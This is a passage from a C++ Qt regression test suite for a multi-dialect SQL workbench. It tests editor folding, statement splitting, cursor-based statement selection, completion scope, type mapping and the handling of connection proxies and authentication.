                             QStringLiteral("WHERE id IN (\n SELECT x FROM t2\n) OR id=2;"),
                             QStringLiteral("/* 订单\nblock\n*/ WHERE x=2;"),
                             QStringLiteral("WHERE id IN (\n 1,\n 2\n);")}) {
        const auto text = QStringLiteral("SELECT id FROM t\n") + tail;
        for (bool background : {false, true}) {
            FoldEditor editor;
            editor.setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, "app", "public");
            editor.setPlainText(text);
            if (background) {
                editor.show();
                QTRY_VERIFY(editor.hasFoldActions());
            }
            const auto block = [&](int i) { return editor.document()->findBlockByNumber(i); };
            editor.setTextCursor(QTextCursor(block(1)));
            editor.foldCurrentBlock();
            QVERIFY(block(1).isVisible() && !block(2).isVisible());
            QCOMPARE(editor.document()->lastBlock().isVisible(), !tail.endsWith(QStringLiteral(");")));
            editor.unfoldAllBlocks();
            QVERIFY(block(2).isVisible() && editor.document()->lastBlock().isVisible());
            QCOMPARE(editor.toPlainText(), text);
        }
    }
    const auto sql = QStringLiteral("-- region 订单\nSELECT 1;\nSELECT * FROM a\nLEFT JOIN b\n"
                                    "  ON b.id=a.id\n  AND b.n<>1\nWHERE a.id>0;\n-- endregion\nSELECT 2;");
    for (bool background : {false, true}) {
        FoldEditor editor;
        editor.setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, "app", "public");
        editor.setPlainText(sql);
        if (background) {
            editor.show();
            QTRY_VERIFY(editor.hasFoldActions());
        }
        const auto block = [&](int i) { return editor.document()->findBlockByNumber(i); };
        editor.setTextCursor(QTextCursor(block(0)));
        editor.foldCurrentBlock();
        QVERIFY(block(0).isVisible() && !block(1).isVisible() && !block(7).isVisible() && block(8).isVisible());
        editor.unfoldAllBlocks();
        editor.setTextCursor(QTextCursor(block(3)));
        editor.foldCurrentBlock();
        QVERIFY(block(3).isVisible() && !block(4).isVisible() && !block(5).isVisible() && block(6).isVisible());
        editor.unfoldAllBlocks();
        editor.disableFolding();
        editor.foldCurrentBlock();
        editor.foldAllBlocks();
        QVERIFY(block(4).isVisible() && block(7).isVisible());
        QCOMPARE(editor.toPlainText(), sql);
    }
}

void WorkbenchRegressionTest::testCommentedQueryResultSelection() {
    using namespace quesail;
    ConnectionProfile profile;
    profile.driver = DatabaseKind::Vastbase;
    QueryPane pane({profile}, WorkspaceTabKind::Query);
    pane.setConnectionCapabilities(profile.driver, true);
    for (const std::string source : {"--12313\r\nSELECT COUNT(*) FROM shipments LIMIT 100;",
                                     "-- 报表; 🚢\nSELECT 'a;--b' AS label;",
                                     "/* SELECT ; */ SELECT 1;",
                                     "-- 前缀\rWITH batch AS (SELECT 1 AS v) SELECT v FROM batch;"}) {
        const auto spans = sql::splitStatements(source, scriptDialect(profile.driver));
        QCOMPARE(spans.size(), std::size_t(1));
        QueryOutcome outcome;
        outcome.analysis = analyzeQueryScript(profile, "public", source, spans, cancellation());
        QCOMPARE(outcome.analysis.statements.size(), 1);
        const auto &statement = outcome.analysis.statements.front();
        QVERIFY2(statement.state == SqlAnalysisState::Parsed, qPrintable(statement.detail));
        QCOMPARE(statement.kind, QString("SELECT"));
        pane.editor->setPlainText(QString::fromStdString(source));
        outcome.attemptedStatements = outcome.executedStatements = 1;
        outcome.result.columns = QStringList{"qty"};
        outcome.result.title = "amounts";
        outcome.result.rows = {{42}};
        for (const bool multiple : {true, false}) {
            outcome.results.clear();
            if (multiple) outcome.results.append(outcome.result);
            pane.resultTabs->setCurrentWidget(pane.messages);
            pane.applyOutcome(outcome, {}, &profile);
            QVERIFY(pane.resultTabs->currentWidget() == pane.table);
            QCOMPARE(pane.resultTabs->tabText(pane.resultTabs->currentIndex()), QString("amounts"));
            QCOMPARE(pane.model->rowCount(), 1);
            QCOMPARE(pane.model->displayedResult().rows.front().front().toInt(), 42);
        }
    }
    QueryOutcome empty;
    empty.result.columns = QStringList{"qty"};
    pane.applyOutcome(empty, {}, &profile);
    QVERIFY(pane.resultTabs->currentWidget() == pane.table);
    QCOMPARE(pane.model->rowCount(), 0);
    QCOMPARE(pane.model->columnCount(), 1);
    empty.result.error = "synthetic failure";
    pane.applyOutcome(empty, {}, &profile);
    QVERIFY(pane.resultTabs->currentWidget() == pane.messages);
    empty.result.error.clear();
    empty.result.cancelled = true;
    pane.applyOutcome(empty, {}, &profile);
    QVERIFY(pane.resultTabs->currentWidget() == pane.messages);
    pane.applyOutcome(QueryOutcome{}, {}, &profile);
    QVERIFY(pane.resultTabs->currentWidget() == pane.messages);
}

void WorkbenchRegressionTest::testSelectedSqlLineBreaks() {
    for (const auto driver : {quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::Vastbase}) {
        quesail::ConnectionProfile profile;
        profile.driver = driver;
        QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
        pane.setConnectionCapabilities(driver, true);
        const QString lead = QString::fromUtf8("SELECT '😀';\n");
        const QString selected = QString::fromUtf8("-- 报表; GO\nSELECT 42;\n-- 尾注");
        for (const auto separator : {QChar('\n'), QChar(QChar::LineSeparator)}) {
            auto input = selected;
            input.replace('\n', separator);
            pane.editor->setPlainText(lead + input + "\nSELECT 7;");
            auto cursor = pane.editor->textCursor();
            cursor.setPosition(int(lead.size() + input.size()));
            cursor.setPosition(int(lead.size()), QTextCursor::KeepAnchor);
            pane.editor->setTextCursor(cursor);
            QCOMPARE(pane.editor->selectedSqlOrAll(), selected);
            QSignalSpy explain(&pane, &QueryPane::explainRequested);
            pane.explainCurrent();
            QCOMPARE(explain.size(), 1);
            QCOMPARE(explain.first()[0].toString(), selected);
            QCOMPARE(explain.first()[1].toInt(), int(lead.size()));
        }
    }
}

void WorkbenchRegressionTest::testStatementAtLineEnd() {
    for (const auto driver : {quesail::DatabaseKind::PostgreSQL, quesail::DatabaseKind::MySQL,
                              quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::SQLite}) {
        quesail::ConnectionProfile profile;
        profile.driver = driver;
        QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
        pane.setConnectionCapabilities(driver, true);
        const QString first = QString::fromUtf8("SELECT '😀;报表';");
        const auto read = [&](QString marked) {
            const auto pos = marked.indexOf('|');
            marked.remove(pos, 1);
            pane.editor->setPlainText(marked);
            auto cursor = pane.editor->textCursor();
            cursor.setPosition(int(pos));
            pane.editor->setTextCursor(cursor);
            return pane.statementAtCursor().trimmed();
        };
        const auto expected = driver == quesail::DatabaseKind::SQLServer ? first : first.chopped(1);
        QCOMPARE(read(first + "|\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " \t | \nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + "|  SELECT 2;"), expected);
        QCOMPARE(read(first + " -- 只读|预览\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " -- 只读预览|\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " /* 只读|预览 */\nDELETE FROM archive;"), expected);
        QCOMPARE(read(first + " /* 只读预览 */ |\nDELETE FROM archive;"), expected);
        QVERIFY(read(first + " /* 注释 */ |SELECT 2;").contains("SELECT 2"));
        QVERIFY(read(first + "\n-- 标题|\nSELECT 2;").contains("SELECT 2"));
        QVERIFY(read(first + " SELECT '-- 文字|';").contains("文字"));
        if (driver == quesail::DatabaseKind::MySQL) {
            QCOMPARE(read(first + " # 只读|\nDELETE FROM archive;"), expected);
            QVERIFY(read(first + " --5|;").contains("--5"));
        }
        QVERIFY(read(first + "  |SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "|SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "\n|SELECT 2;").startsWith("SELECT 2"));
        QVERIFY(read(first + "\n-- header\nSEL|ECT 2;").contains("SELECT 2"));
    }
}

void WorkbenchRegressionTest::testInterSystemsStatementBoundary() {
    using K = quesail::DatabaseKind;
    for (auto kind : {K::Iris, K::Cache}) {
        quesail::ConnectionProfile profile;
        profile.driver = kind;
        QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
        pane.setConnectionCapabilities(kind, true);
        const auto first = QStringLiteral("SELECT id FROM items WHERE label [ '测;试😀'");
        const auto second = QStringLiteral("\nSELECT label FROM items WHERE id = 42");
        pane.editor->setPlainText(first + ";" + second + ";");
        auto cursor = pane.editor->textCursor();
        int start = -1;
        cursor.setPosition(int(first.indexOf('[')) + 1);
        pane.editor->setTextCursor(cursor);
        QCOMPARE(pane.statementAtCursor(&start), first);
        QCOMPARE(start, 0);
        cursor.setPosition(int(first.size()) + 7);
        pane.editor->setTextCursor(cursor);
        QCOMPARE(pane.statementAtCursor(&start), second);
        QCOMPARE(start, int(first.size()) + 1);
        const QString line = QStringLiteral("SELECT %nolock id FROM items WHERE label [ '测;试😀' AND city %STARTSWITH 'A'");
        QStringList spans;
        applySqlBlockColors(line, kind, false, [&](int pos, int len, const QColor&) {
            spans << line.mid(pos, len);
        });
        QVERIFY(spans.contains("%nolock"));
        QVERIFY(spans.contains("%STARTSWITH"));
        QVERIFY(spans.contains(QStringLiteral("'测;试😀'")));
    }
    const auto access = QStringLiteral("SELECT [begin;end] FROM records WHERE stamp = #2025-04-11#");
    QStringList spans;
    applySqlBlockColors(access, K::Access, false, [&](int pos, int len, const QColor&) {
        spans << access.mid(pos, len);
    });
    QVERIFY(spans.contains("#2025-04-11#"));
    QVERIFY(!spans.contains("end"));
}

void WorkbenchRegressionTest::testCurrentStatementClientCommands() {
    quesail::ConnectionProfile profile;
    profile.driver = quesail::DatabaseKind::MySQL;
    QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
    pane.setConnectionCapabilities(profile.driver, true);
    const QString header = QString::fromUtf8("SELECT '😀';\nDELIMITER //");
    const QString body = QString::fromUtf8("\nCREATE PROCEDURE p() BEGIN SELECT '测试'; END");
    pane.editor->setPlainText(header + body + "// -- note\nDELETE FROM q//\nDELIMITER ;");
    const auto move = [&](int position) {
        auto cursor = pane.editor->textCursor();
        cursor.setPosition(position);
        pane.editor->setTextCursor(cursor);
    };
    int start = -1;
    QString hint;
    move(int(header.size()));
    QVERIFY(pane.statementAtCursor(&start, &hint).isEmpty());
    QVERIFY(!hint.isEmpty());
    QCOMPARE(start, 0);
    QSignalSpy requests(&pane, &QueryPane::explainRequested);
    QSignalSpy statuses(&pane, &QueryPane::statusRequested);
    pane.explainCurrent();
    QCOMPARE(requests.count(), 0);
    QCOMPARE(statuses.count(), 1);
    QCOMPARE(statuses.first().first().toString(), hint);
    move(int(header.size() + body.size() + 2));
    const auto executable = QStringLiteral("DELIMITER //") + body;
    QCOMPARE(pane.statementAtCursor(&start, &hint), executable);
    QCOMPARE(start, int(header.indexOf("DELIMITER")));
    QCOMPARE(start + executable.indexOf("测试"), pane.editor->toPlainText().indexOf("测试"));
    QVERIFY(hint.isEmpty());
    move(int(header.size() + body.size() + 8));
    QCOMPARE(pane.statementAtCursor(), executable);
    move(int(pane.editor->toPlainText().size()));
    QVERIFY(pane.statementAtCursor().isEmpty());
    const auto preceding = header + QString::fromUtf8("\nDELETE FROM ignored WHERE note='🍂'//");
    pane.editor->setPlainText(preceding + body + "//\nDELIMITER ;");
    move(int(preceding.size() + body.size()));
    QCOMPARE(pane.statementAtCursor(&start), executable);
    QCOMPARE(start + executable.indexOf("测试"), pane.editor->toPlainText().indexOf("测试"));
}

void WorkbenchRegressionTest::testCurrentStatementTerminator() {
    quesail::ConnectionProfile profile;
    profile.driver = quesail::DatabaseKind::SQLServer;
    QueryPane pane({profile}, quesail::WorkspaceTabKind::Query);
    pane.setConnectionCapabilities(profile.driver, true);
    const QString lead = QChar(0xfeff) + QString::fromUtf8("SELECT '😀';");
    const QString merge = QString::fromUtf8("\n-- 合并\nMERGE INTO t USING s ON t.id=s.id WHEN MATCHED THEN DELETE");
    const auto atMerge = [&](const QString &tail, int *begin) {
        pane.editor->setPlainText(lead + merge + tail);
        auto cursor = pane.editor->textCursor();
        cursor.setPosition(int(lead.size() + merge.indexOf("MERGE")));
        pane.editor->setTextCursor(cursor);
        return pane.statementAtCursor(begin);
    };
    int start = -1;
    QCOMPARE(atMerge("; SELECT 2;", &start), merge + ";");
    QCOMPARE(start, int(lead.size()));
    QCOMPARE(atMerge(";\nGO\nSELECT 2;", &start), merge + ";");
    QCOMPARE(atMerge("", &start), merge);
    pane.setConnectionCapabilities(quesail::DatabaseKind::PostgreSQL, true);
    pane.editor->setPlainText("SELECT 1; SELECT 2;");
    QCOMPARE(pane.statementAtCursor(&start), QString("SELECT 1"));
    QCOMPARE(start, 0);
}

void WorkbenchRegressionTest::testDesktopCompletionScope() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::PostgreSQL, DatabaseKind::MySQL}) {
        auto snap = std::make_shared<MetadataSnapshot>();
        snap->driver = kind;
        snap->database = "app";
        snap->schema = kind == DatabaseKind::PostgreSQL ? "public" : "app";
        snap->searchPath = {snap->schema};
        snap->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        snap->verified = snap->columnsComplete = snap->tablesComplete = true;
        MetadataObject table;
        table.database = snap->database;
        table.schema = snap->schema;
        table.kind = "table";
        table.name = "users";
        table.columns = {{"id", "int"}, {"name", "text"}, {"DisplayName", "text"}, {"total.cost", "int"}};
        snap->objects.push_back(table);
        table.name = "orders";
        table.columns = {{"id", "int"}, {"amount", "int"}};
        snap->objects.push_back(table);

        QString sql;
        int caret = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, snap->database, snap->schema, false);
        controller.setMetadataSnapshot(snap, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        const auto request = [&](QString input) {
            caret = int(input.indexOf('|'));
            sql = input.remove(caret, 1);
            ready.clear();
            controller.request(SqlCompletionController::Activation::Manual);
        };
        const auto column = [&](const QString &label) {
            const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
            for (const auto &item : result.items)
                if (item.kind == "column" && item.label == label) return item.insertText;
            return QString{};
        };
        if (kind == DatabaseKind::MySQL) {
            const QString nested = "SELECT * FROM app.users u WHERE EXISTS (SELECT 1 FROM app.orders o, ";
            request(nested + "app.| )");
            QTRY_VERIFY(!ready.isEmpty());
            const auto sources = qvariant_cast<EditorCompletionResult>(ready.first().first());
            for (const auto &tableName : {"users", "orders"}) {
                const auto candidate = std::find_if(sources.items.cbegin(), sources.items.cend(), [&](const auto &entry) {
                    return entry.kind == "table" && entry.label == tableName;
                });
                QVERIFY(candidate != sources.items.cend());
                QCOMPARE(candidate->begin, caret);
                QCOMPARE(candidate->end, caret);
                QCOMPARE(candidate->insertText, QString::fromLatin1(tableName));
            }
            request(nested + "app.users c WHERE c.id = o.| )");
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("amount"), QString("amount"));
            QVERIFY(column("name").isEmpty());
            request(nested + "app.users c WHERE c.id = u.| ORDER BY )");
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("name"), QString("name"));
            QVERIFY(column("amount").isEmpty());
        }
        request(QString::fromUtf8("/* 金额😀 */ SELECT id，n|ame FROM users;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto fullWidth = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto name = std::find_if(fullWidth.items.cbegin(), fullWidth.items.cend(), [](const auto &item) {
            return item.kind == "column" && item.label == "name";
        });
        QVERIFY(name != fullWidth.items.cend());
        QCOMPARE(name->begin, sql.indexOf("name"));
        QCOMPARE(name->end, name->begin + 4);

        request(QString::fromUtf8("/* 金额😀 */ SELECT u.*| FROM users u;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto projection = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto all = std::find_if(projection.items.cbegin(), projection.items.cend(), [](const auto &item) {
            return item.label == QStringLiteral("展开全部字段");
        });
        QVERIFY(all != projection.items.cend());
        QCOMPARE(all->begin, sql.lastIndexOf('*'));
        QCOMPARE(all->end, caret);
        QVERIFY(all->insertText.startsWith("id, u.name, "));
        QCOMPARE(all->cursor, all->insertText.size());

        const auto path = snap->schema + ".users";
        request(QString::fromUtf8("/* 金额😀 */ SELECT %1.|* FROM %1;").arg(path));
        QTRY_VERIFY(!ready.isEmpty());
        const auto qualified = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto expanded = std::find_if(qualified.items.cbegin(), qualified.items.cend(), [](const auto &item) {
            return item.label == QStringLiteral("展开全部字段");
        });
        QVERIFY(expanded != qualified.items.cend());
        QCOMPARE(expanded->begin, caret);
        QCOMPARE(expanded->end, caret + 1);
        QVERIFY(expanded->insertText.startsWith("id, " + path + ".name, "));
        QCOMPARE(expanded->cursor, expanded->insertText.size());

        request(QString::fromUtf8("/* 金额😀 */ SELECT ab|s -- 保留参数\n(-2); SELECT 3;"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto functions = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto absItem = std::find_if(functions.items.cbegin(), functions.items.cend(), [](const auto &item) {
            return item.label == "ABS";
        });
        QVERIFY(absItem != functions.items.cend());
        auto editedCall = sql;
        editedCall.replace(absItem->begin, absItem->end - absItem->begin, absItem->insertText);
        QCOMPARE(editedCall, QString::fromUtf8("/* 金额😀 */ SELECT ABS -- 保留参数\n(-2); SELECT 3;"));
        QCOMPARE(absItem->cursor, 3);
        request("WITH users AS (SELECT 1 AS custom_id) SELECT | FROM users");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("custom_id"), QString("custom_id"));
        QVERIFY(column("name").isEmpty());
        request("WITH users AS (SELECT 1 AS custom_id) SELECT n| FROM users");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("name").isEmpty());
        request("SELECT | FROM users u JOIN orders o ON u.id=o.id");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("id").isEmpty());
        QCOMPARE(column("u.id"), QString("u.id"));
        QCOMPARE(column("o.id"), QString("o.id"));
        controller.setQualifyColumnsWithAlias(true);
        request(QStringLiteral("/* 中文😀 */ SELECT na|me FROM users u"));
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("u.name"), QString("u.name"));
        const auto qualifiedResult = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto aliasItem = std::find_if(qualifiedResult.items.cbegin(), qualifiedResult.items.cend(),
            [](const auto &item) { return item.label == "u.name"; });
        QVERIFY(aliasItem != qualifiedResult.items.cend());
        auto edited = sql;
        edited.replace(aliasItem->begin, aliasItem->end - aliasItem->begin, aliasItem->insertText);
        QCOMPARE(edited, QStringLiteral("/* 中文😀 */ SELECT u.name FROM users u"));
        QCOMPARE(aliasItem->cursor, 6);
        request("SELECT u.na| FROM users u");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("name"), QString("name"));
        controller.setQualifyColumnsWithAlias(false);
        request("SELECT na| FROM users u");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("name"), QString("name"));
        request("UPDATE users SET id=3, |");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(column("id").isEmpty());
        QCOMPARE(column("name"), QString("name"));
        request("SELECT | FROM users WHERE (");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("total.cost"), kind == DatabaseKind::PostgreSQL ? QString("\"total.cost\"") : QString("`total.cost`"));
        if (kind == DatabaseKind::PostgreSQL) {
            request("SELECT | FROM users AS u(k, title)");
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("k"), QString("k"));
            QCOMPARE(column("title"), QString("title"));
            QVERIFY(column("name").isEmpty() && column("id").isEmpty());
            QCOMPARE(column("DisplayName"), QString("\"DisplayName\""));
        }
        // Check the desktop snapshots too. MySQL puts the other table in a
        // related database, PostgreSQL stores both schemas in the same snapshot.
        auto local = std::make_shared<MetadataSnapshot>(*snap);
        table.name = "users";
        table.schema = "archive";
        table.columns = {{"id", "int"}, {"external_key", "int"}};
        if (kind == DatabaseKind::PostgreSQL) {
            local->objects.push_back(table);
            controller.setMetadataSnapshot(local, {});
        } else {
            auto archive = std::make_shared<MetadataSnapshot>(*snap);
            archive->database = archive->schema = table.database = "archive";
            archive->searchPath = {archive->schema};
            archive->objects = {table};
            auto unrelated = std::make_shared<MetadataSnapshot>(*archive);
            unrelated->identity = "different-connection";
            unrelated->objects.first().columns = {{"wrong_field", "int"}};
            auto foreign = std::make_shared<MetadataSnapshot>(*unrelated);
            foreign->database = "archive_foreign";
            auto invalid = std::make_shared<MetadataSnapshot>(*archive);
            invalid->database = "archive_invalid";
            invalid->invalidated = true;
            controller.setMetadataSnapshot(local, {unrelated, foreign, invalid, archive});
            const QString assignment = QString::fromUtf8("/* 订单😀 */ SELECT 1 INTO @'订单-key'; SELECT ");
            request(assignment + QString::fromUtf8("@`订| FROM `users`; SELECT 2;"));
            QTRY_VERIFY(!ready.isEmpty());
            const auto variables = qvariant_cast<EditorCompletionResult>(ready.first().first());
            const auto variable = std::find_if(variables.items.cbegin(), variables.items.cend(), [](const auto &item) {
                return item.kind == "variable" && item.label == QString::fromUtf8("@`订单-key`");
            });
            QVERIFY(variable != variables.items.cend());
            auto completed = sql;
            completed.replace(variable->begin, variable->end - variable->begin, variable->insertText);
            QCOMPARE(completed, assignment + QString::fromUtf8("@`订单-key` FROM `users`; SELECT 2;"));
            const QString prelude = QString::fromUtf8("-- 订单😀\nDELIMITER $$\n"
                "CREATE PROCEDURE archive.report_users(IN p_id INT) BEGIN SELECT u.");
            const QString tail = " FROM `users` u WHERE u.id=p_id; END$$\nDELIMITER ;\nSELECT name FROM users;";
            request(prelude + "`ex|t" + tail);
            QTRY_VERIFY(!ready.isEmpty());
            const auto routineItems = qvariant_cast<EditorCompletionResult>(ready.first().first());
            const auto entry = std::find_if(routineItems.items.cbegin(), routineItems.items.cend(),
                [](const auto &item) { return item.kind == "column" && item.label == "external_key"; });
            QVERIFY(entry != routineItems.items.cend());
            auto applied = sql;
            applied.replace(entry->begin, entry->end - entry->begin, entry->insertText);
            QCOMPARE(applied, prelude + "`external_key`" + tail);
            request(prelude + "|" + tail);
            QTRY_VERIFY(!ready.isEmpty());
            QCOMPARE(column("external_key"), QString("external_key"));
            QVERIFY(column("wrong_field").isEmpty() && column("name").isEmpty());
        }
        const QString lead = QString::fromUtf8("/* 查询😀 */ SELECT * FROM ");
        const QString suffix = QString::fromUtf8(" /* 保留 */ .users; SELECT 2");
        request(lead + "ar|chive" + suffix);
        QTRY_VERIFY(!ready.isEmpty());
        const auto namespaces = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto owner = std::find_if(namespaces.items.cbegin(), namespaces.items.cend(), [](const auto &item) {
            return item.label == "archive";
        });
        QVERIFY(owner != namespaces.items.cend());
        QCOMPARE(owner->kind, kind == DatabaseKind::PostgreSQL ? QString("schema") : QString("database"));
        QCOMPARE(owner->cursor, 7);
        auto completedSource = sql;
        completedSource.replace(owner->begin, owner->end - owner->begin, owner->insertText);
        QCOMPARE(completedSource, lead + "archive" + suffix);
        QVERIFY(std::none_of(namespaces.items.cbegin(), namespaces.items.cend(), [](const auto &item) {
            return item.label == "archive_foreign" || item.label == "archive_invalid" || item.kind == "table";
        }));
        request("SELECT | FROM users JOIN archive.users ON 1=1");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("archive.users.id"), QString("archive.users.id"));
        QCOMPARE(column(snap->schema + ".users.id"), snap->schema + ".users.id");
        QCOMPARE(column("external_key"), QString("external_key"));
        QVERIFY(column("id").isEmpty() && column("users.id").isEmpty() && column("wrong_field").isEmpty());
        request("SELECT * FROM users JOIN archive.users ON archive.users.|");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(column("external_key"), QString("external_key"));
        QVERIFY(column("name").isEmpty());
        request(QString::fromUtf8("/* 查询😀 */ sf|; SELECT 2"));
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        QVERIFY(!result.items.isEmpty());
        const auto &item = result.items.front();
        QCOMPARE(item.kind, QString("snippet"));
        QCOMPARE(item.insertText.mid(item.cursor, item.selection), QString("table_name"));
        QCOMPARE(sql.replace(item.begin, item.end - item.begin, item.insertText),
                 QString::fromUtf8("/* 查询😀 */ SELECT * FROM table_name; SELECT 2"));
    }
}

void WorkbenchRegressionTest::testMigrationBigintPreservation() {
    // BIGINT must never be narrowed to INT during cross-dialect mapping.
    const QString mssqlToPg = quesail::mapColumnTypeBetweenDialects(
        QStringLiteral("BIGINT"), quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::PostgreSQL);
    QCOMPARE(mssqlToPg.toUpper(), QStringLiteral("BIGINT"));

    const QString mysqlToMssql = quesail::mapColumnTypeBetweenDialects(
        QStringLiteral("BIGINT"), quesail::DatabaseKind::MySQL, quesail::DatabaseKind::SQLServer);
    QCOMPARE(mysqlToMssql.toUpper(), QStringLiteral("BIGINT"));
}

void WorkbenchRegressionTest::testSprintACloudAuthSnowflakeAndProxy() {
    quesail::ConnectionProfile p;
    p.driver = quesail::DatabaseKind::Snowflake;
    p.host = QStringLiteral("acct.snowflakecomputing.com");
    p.port = 443;
    p.user = QStringLiteral("analyst");
    p.tls = false;
    p.advanced.snowflakeAuthMode = quesail::SnowflakeAuthMode::KeyPair;
    p.advanced.snowflakePrivateKeyFile = QStringLiteral("/tmp/nonexistent-key.p8");
    p.cloudAuth.provider = quesail::CloudAuthProvider::AwsIamRds;
    p.cloudAuth.profileName = QStringLiteral("dev-sso");
    p.secretReference.kind = quesail::SecretManagerKind::HashiCorpVault;
    p.secretReference.referenceUri = QStringLiteral("vault://kv/data/db#token");
    p.proxy.type = quesail::ConnectionProxyType::Http;
    p.proxy.host = QStringLiteral("proxy.corp.local");
    p.proxy.port = 8443;
    p.proxy.user = QStringLiteral("proxy_user");
    p.proxy.password = QStringLiteral("synthetic-proxy-val");
    p.proxy.savePassword = true;

    QVERIFY(quesail::usesDynamicCredentials(p));
    QVERIFY(quesail::snowflakeUsesExternalAuth(p));
    QVERIFY(quesail::usesExternalDatabaseAuth(p));
    QVERIFY(quesail::supportsConnectionProxy(quesail::DatabaseKind::Snowflake));
    QVERIFY(quesail::supportsConnectionProxy(quesail::DatabaseKind::BigQuery));
    QVERIFY(!quesail::supportsConnectionProxy(quesail::DatabaseKind::Access));
    QVERIFY(!quesail::supportsConnectionProxy(quesail::DatabaseKind::SQLite));

    // Proxy password must never be emitted to serialized connection options JSON.
    const QJsonObject json = quesail::connectionOptionsJson(p);
    const QByteArray bytes = QJsonDocument(json).toJson(QJsonDocument::Compact);
    QVERIFY(!bytes.contains("synthetic-proxy-val"));

    quesail::ConnectionProfile restored;
    restored.driver = p.driver;
    quesail::readConnectionOptions(restored, json);
    QCOMPARE(restored.advanced.snowflakeAuthMode, quesail::SnowflakeAuthMode::KeyPair);
    QCOMPARE(restored.advanced.snowflakePrivateKeyFile, p.advanced.snowflakePrivateKeyFile);
    QCOMPARE(restored.cloudAuth, p.cloudAuth);
    QCOMPARE(restored.secretReference, p.secretReference);
    QCOMPARE(restored.proxy.type, quesail::ConnectionProxyType::Http);
    QCOMPARE(restored.proxy.host, QStringLiteral("proxy.corp.local"));
    QCOMPARE(restored.proxy.port, 8443);
    QCOMPARE(restored.proxy.user, QStringLiteral("proxy_user"));
    QVERIFY(restored.proxy.savePassword);
    QVERIFY(restored.proxy.password.isEmpty());
    QVERIFY(p != restored);
    restored.proxy.password = p.proxy.password;
    p.host = restored.host;
    p.port = restored.port;
    p.user = restored.user;
    p.tls = restored.tls;
    QCOMPARE(restored.proxy, p.proxy);

    // Snowflake JDBC auth property mapping
    p.password = QStringLiteral("synthetic-key-pass");
    const auto kpProps = quesail::buildSnowflakeJdbcAuthProperties(p);
    QCOMPARE(kpProps.size(), 3);
    QCOMPARE(kpProps[0].second, QStringLiteral("SNOWFLAKE_JWT"));
    QCOMPARE(kpProps[1].second, QStringLiteral("/tmp/nonexistent-key.p8"));
    QCOMPARE(kpProps[2].second, QStringLiteral("synthetic-key-pass"));

    p.advanced.snowflakeAuthMode = quesail::SnowflakeAuthMode::ExternalBrowserSso;
    const auto ssoProps = quesail::buildSnowflakeJdbcAuthProperties(p);
    QCOMPARE(ssoProps.size(), 1);
    QCOMPARE(ssoProps[0].first, QStringLiteral("authenticator"));
    QCOMPARE(ssoProps[0].second, QStringLiteral("externalbrowser"));

    // Proxy validation catches conflict with SSH tunnel & valid config passes
    quesail::validateConnectionProxy(p);
    p.ssh.enabled = true;
    bool threwConflict = false;
    try {
        quesail::validateConnectionProxy(p);
    } catch (const std::runtime_error &) {
        threwConflict = true;
    }
    QVERIFY(threwConflict);
}

void WorkbenchRegressionTest::testSprintB1NavigationDisplayAndClone() {
    const QStringList prefixes = quesail::parseHiddenTablePrefixes(QStringLiteral("t_, tbl_, T_ , sys_tmp_"));
    QCOMPARE(prefixes.size(), 3);
    QCOMPARE(prefixes.first(), QStringLiteral("sys_tmp_")); // longest-first

    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("tbl_orders"), prefixes), QStringLiteral("orders"));
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("T_Users"), prefixes), QStringLiteral("Users"));
    // Never strip when remainder would be empty
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("t_"), prefixes), QStringLiteral("t_"));
    QCOMPARE(quesail::formatTableDisplayName(QStringLiteral("customers"), prefixes), QStringLiteral("customers"));

    QCOMPARE(quesail::formatCompactRowCount(-1), QString());
    QCOMPARE(quesail::formatCompactRowCount(0), QStringLiteral("0"));
    QCOMPARE(quesail::formatCompactRowCount(999), QStringLiteral("999"));
    QCOMPARE(quesail::formatCompactRowCount(1250), QStringLiteral("1.3K"));
    QCOMPARE(quesail::formatCompactRowCount(15000), QStringLiteral("15K"));
    QCOMPARE(quesail::formatCompactRowCount(2400000), QStringLiteral("2.4M"));
